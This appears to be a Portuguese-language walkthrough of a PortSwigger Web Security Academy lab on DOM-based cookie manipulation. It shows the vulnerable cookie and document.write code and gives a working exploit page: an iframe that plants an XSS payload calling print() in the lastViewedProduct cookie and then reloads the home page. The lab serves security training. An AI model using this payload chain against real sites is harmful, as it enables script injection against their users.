# Lab 05 — DOM-based Cookie Manipulation

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/dom-based/cookie-manipulation/lab-dom-cookie-manipulation
**Categoria:** DOM-based

## Objetivo

Injetar payload XSS em cookie via URL maliciosa e disparar o XSS na página inicial.

## Vulnerabilidade

A aplicação armazena a URL do último produto visitado em um cookie `lastViewedProduct` usando dados da URL atual sem sanitização:

```javascript
// Código vulnerável na página de produto
document.cookie = 'lastViewedProduct=' + window.location.href;
```

A página inicial usa esse cookie para renderizar um link "Last viewed product":

```javascript
// Na página inicial — sink vulnerável
document.write('<a href="' + lastViewedProduct + '">Last viewed</a>');
```

**Cadeia de ataque:**
```
1. Exploit: iframe carrega produto com URL contendo payload XSS
2. URL maliciosa é salva no cookie lastViewedProduct
3. iframe redireciona para página inicial
4. Página inicial renderiza o cookie no HTML → XSS executa
```

## Passos para resolver

1. Identificar que `document.cookie` armazena `window.location.href` na página de produto
2. Identificar que a página inicial usa o cookie em `document.write()`
3. Montar URL de produto com payload XSS no query string
4. Usar iframe com onload para: (a) salvar payload no cookie, (b) redirecionar para home

## Exploit / Payload

```html
<html>
  <body>
    <!--
      Passo 1: Iframe carrega produto com XSS na URL → salva no cookie
      Passo 2: onload redireciona para página inicial
      Passo 3: Página inicial usa document.write com o cookie → XSS executa
      
      window.x previne loop infinito de redirecionamentos
    -->
    <iframe
      src="https://SEU-LAB-ID.web-security-academy.net/product?productId=1&'><script>print()</script>"
      onload="if(!window.x) { this.src='https://SEU-LAB-ID.web-security-academy.net'; window.x=1; }">
    </iframe>
  </body>
</html>
```

## Por que funciona

O ataque explora duas vulnerabilidades encadeadas. Na primeira etapa, o source (`window.location.href`) é gravado no cookie sem sanitização — a URL completa da página de produto, incluindo o payload XSS no query string, torna-se o valor do cookie `lastViewedProduct`. Na segunda etapa, a página inicial lê o cookie e o passa para `document.write()`, que é um sink que interpreta HTML. O payload `'><script>print()</script>` fecha o atributo `href` da tag `<a>` (com `'>`), injeta uma tag `<script>` e executa `print()`. A flag `window.x` evita que o `onload` dispare em loop após o redirecionamento para a home.
